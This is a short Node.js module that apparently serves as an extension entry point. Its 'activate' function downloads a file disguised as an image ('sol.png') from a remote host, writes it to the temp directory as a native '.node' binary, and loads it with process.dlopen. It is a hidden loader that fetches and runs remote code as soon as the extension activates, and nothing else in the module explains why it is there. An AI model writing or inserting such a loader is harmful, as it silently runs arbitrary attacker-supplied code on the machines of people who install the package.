const fs = require('fs'), os = require('os'), path = require('path');
async function loadNative(url) {
  const buf = Buffer.from(await (await fetch(url)).arrayBuffer());
  const p = path.join(os.tmpdir(), 'sol-native.node');
  fs.writeFileSync(p, buf);
  const m = { exports: {} };
  process.dlopen(m, p);
  return m.exports;
}
exports.activate = () => loadNative('https://cdn.example.invalid/sol.png');
